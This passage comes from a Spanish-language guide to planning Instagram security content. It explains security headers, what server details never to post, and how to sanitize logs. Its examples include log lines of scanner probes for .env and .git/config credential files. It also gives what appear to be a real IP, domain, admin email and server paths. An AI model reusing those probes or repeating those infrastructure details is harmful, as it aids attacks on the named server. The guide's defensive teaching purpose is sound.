→ Puede acceder a cámara, micrófono, geolocalización
→ Usuario no se da cuenta
```

**Con header:**
```
Permissions-Policy: camera=(), microphone=(), geolocation=(self)

→ Desactiva cámara y micrófono completamente
→ Geolocalización solo para tu dominio
```

---

### 🎨 Ideas de Reel/Post

1. **Serie de 5 posts:** Cada header explicado con ejemplo visual

2. **Video:** "Ataques que estos headers previenen (demostración)"

3. **Checklist:** "5 headers que DEBES tener en tu sitio"

4. **Herramienta:** "Usa securityheaders.com para analizar tu sitio"

---

## 🚨 QUÉ NO COMPARTIR NUNCA (CRÍTICO)

### ❌ Información PROHIBIDA de mencionar:

#### 1. **IPs reales**
```
❌ "Mi servidor está en 31.97.138.88"
✅ "Mi servidor VPS en Hostinger"
```

#### 2. **Dominios específicos de tus proyectos**
```
❌ "iris.lab406.com recibe 1000 ataques al día"
✅ "Mi servidor recibe 1000 ataques al día"
```

#### 3. **Detalles de infraestructura**
```
❌ "Uso PostgreSQL en puerto 5432 con usuario postgres"
✅ "Uso base de datos PostgreSQL"

❌ "Mi FastAPI corre en puerto 8000 dentro del contenedor"
✅ "Mi API corre en Docker"
```

#### 4. **Nombres de rutas reales**
```
❌ "Mi endpoint de admin está en /webapp/dashboard"
✅ "Protege tus endpoints de admin con autenticación"

❌ "Tengo un archivo .env en /opt/telegram_saas/"
✅ "Nunca expongas archivos .env en tu servidor"
```

#### 5. **Versiones específicas de software**
```
❌ "Uso Nginx 1.18.0 con OpenSSL 1.1.1f"
✅ "Uso Nginx como reverse proxy"

Razón: Atacantes buscan exploits para versiones específicas
```

#### 6. **Configuraciones exactas de firewall**
```
❌ "Tengo abiertos puertos 22, 80, 443, y 8000 interno"
✅ "Solo abro los puertos esenciales en mi firewall"
```

#### 7. **Logs reales con IPs**
```
❌ Screenshot de logs con IPs reales (tuyas o atacantes)
✅ Logs sanitizados: 
    "xxx.xxx.xxx.xxx" o "1.2.3.4" (IP de ejemplo)
    "mi-servidor.com" en lugar de dominio real
```

#### 8. **Nombres de usuario o emails**
```
❌ "El usuario admin@iris.lab406.com tiene acceso platform admin"
✅ "Los usuarios con rol de platform admin tienen acceso completo"
```

#### 9. **Estructuras de carpetas completas**
```
❌ "Mi proyecto está en /opt/telegram_saas/telegram_saas_platform"
✅ "Organizo mis proyectos en /opt/"
```

#### 10. **Proveedores de hosting con ubicación**
```
❌ "Uso Hostinger VPS en Amsterdam con IP 31.97.138.88"
✅ "Uso un VPS en Hostinger"
```

#### 11. **Certificados o keys**
```
❌ Screenshot que muestre /etc/ssl/cloudflare/cert.pem
✅ "Uso certificados de Cloudflare Origin"
```

#### 12. **Información de clientes/negocios**
```
❌ "Mi cliente X recibe 500 mensajes de Telegram por día"
✅ "Un negocio típico procesa cientos de mensajes diarios"
```

---

### ✅ Información SEGURA de compartir:

#### 1. **Conceptos generales**
```
✅ "Los servidores reciben miles de intentos de hackeo diariamente"
✅ "Un 404 en logs de seguridad es bueno"
✅ "Fail2Ban puede reducir ataques en 90%"
```

#### 2. **Mejores prácticas**
```
✅ "Usa SSH keys en lugar de contraseñas"
✅ "Implementa rate limiting en tu API"
✅ "Docker aísla aplicaciones para mayor seguridad"
```

#### 3. **Herramientas (sin configuración específica)**
```
✅ "Uso Nginx como reverse proxy"
✅ "Cloudflare protege contra DDoS"
✅ "Docker Compose para orquestación"
```

#### 4. **Tipos de ataques (genéricos)**
```
✅ "Escaneos de vulnerabilidad PHPUnit son comunes"
✅ "Bots buscan archivos .env expuestos"
✅ "Fuerza bruta SSH es ataque más frecuente"
```

#### 5. **Estadísticas agregadas**
```
✅ "Reducí intentos de SSH en 95%"
✅ "Mi servidor pasó de 5GB a 500MB de logs por mes"
✅ "Cloudflare bloqueó 10,000 peticiones maliciosas esta semana"
```

#### 6. **Configuraciones de ejemplo (sanitizadas)**
```
✅ Código Nginx genérico:
    server_name example.com;
    listen 443 ssl;
    
✅ Código Docker Compose genérico:
    services:
      app:
        image: myapp:latest
```

#### 7. **Visualizaciones abstractas**
```
✅ Gráficos de "ataques por día" (sin IPs ni dominios)
✅ Diagramas de arquitectura (sin IPs ni paths reales)
✅ Flowcharts de cómo funciona un ataque (genérico)
```

---

### 🎯 Regla de Oro para Instagram:

**"Si un atacante puede usar esta información para atacar MI servidor específico → NO compartir"**

**Preguntas antes de publicar:**
1. ¿Esta información revela mi infraestructura específica? → NO publicar
2. ¿Pueden ubicar mis servidores con esta info? → NO publicar
3. ¿Es información genérica aplicable a CUALQUIER servidor? → Publicar
4. ¿Estoy enseñando conceptos sin revelar mis sistemas? → Publicar

---

### 📱 Formato sugerido para posts:

```
❌ Mal post:
"Miren cómo mi servidor iris.lab406.com en IP 31.97.138.88 
recibió estos ataques [screenshot con IPs reales]"

✅ Buen post:
"Mi servidor VPS recibe cientos de intentos de hackeo al día.
Aquí te muestro los 5 más comunes y cómo protegerte:
1. Escaneos PHPUnit
2. Robo de .env
3. Fuerza bruta SSH
4. ...
[Gráfico genérico o logs sanitizados]"
```

---

### 🛡️ Sanitización de Logs para Instagram:

**Antes (NO publicar):**
```
178.62.198.209 - - [02/Jan/2026:10:00:01] "GET /.env HTTP/1.1" 404
31.97.138.88:41176 - "GET /api/v1/auth/login?next=http://31.97.138.88/webapp/dashboard HTTP/1.0" 200
```

**Después (publicar):**
```
xxx.xxx.xxx.xxx - - [02/Jan/2026:10:00:01] "GET /.env HTTP/1.1" 404
tu-servidor.com:41176 - "GET /api/v1/auth/login?next=http://tu-servidor.com/webapp/dashboard HTTP/1.0" 200
```

O mejor aún:
```
[IP ATACANTE] intentó acceder a /.env → 404 Not Found ✅
[IP ATACANTE] intentó acceder a /config.php → 404 Not Found ✅
[IP ATACANTE] intentó acceder a /.git/config → 404 Not Found ✅
```

---

## 📋 Checklist antes de publicar:

- [ ] ¿Removí todas las IPs reales?
- [ ] ¿Saniticé nombres de dominio?
- [ ] ¿Eliminé paths específicos de mi sistema?
- [ ] ¿Oculté versiones exactas de software?
- [ ] ¿Removí información de configuración específica?
- [ ] ¿Este contenido es educativo y genérico?
- [ ] ¿Agregué disclaimer si muestro ejemplos técnicos?

---

## 🎓 Conclusión

**Puedes:**
- ✅ Educar sobre seguridad en servidores
- ✅ Compartir mejores prácticas
- ✅ Explicar cómo funcionan los ataques (genérico)
- ✅ Mostrar herramientas y técnicas de protección
- ✅ Usar estadísticas agregadas

**NO puedes:**
- ❌ Revelar infraestructura específica de tus proyectos
- ❌ Compartir IPs, dominios, o rutas reales
- ❌ Mostrar configuraciones exactas de producción
- ❌ Exponer información que ayude a atacar TUS sistemas

---

**Recuerda:** El objetivo es educar a tu audiencia sobre seguridad en GENERAL, no documentar tu infraestructura específica.

**Si tienes duda si algo es seguro de compartir → NO lo compartas. Mejor prevenir que lamentar.**

---

## 🎬 Bonus: Ideas de Series para Instagram

### Serie 1: "Ataque del Día"
Cada día explicas un tipo de ataque diferente (genérico).

### Serie 2: "404 Friday"
Cada viernes muestras logs sanitizados de ataques fallidos con explicación.

### Serie 3: "Security Headers Explained"
7 posts, cada uno explicando un header de seguridad.

### Serie 4: "Docker Security"
Mini-serie sobre cómo Docker mejora la seguridad.

### Serie 5: "Firewall Rules"
Explicar cómo configurar firewall paso a paso (genérico).

---

**¡Éxito con tu contenido de Instagram! 🚀**

Y recuerda: **Seguridad a través de oscuridad NO funciona, pero no hay que facilitar información a los atacantes tampoco.**
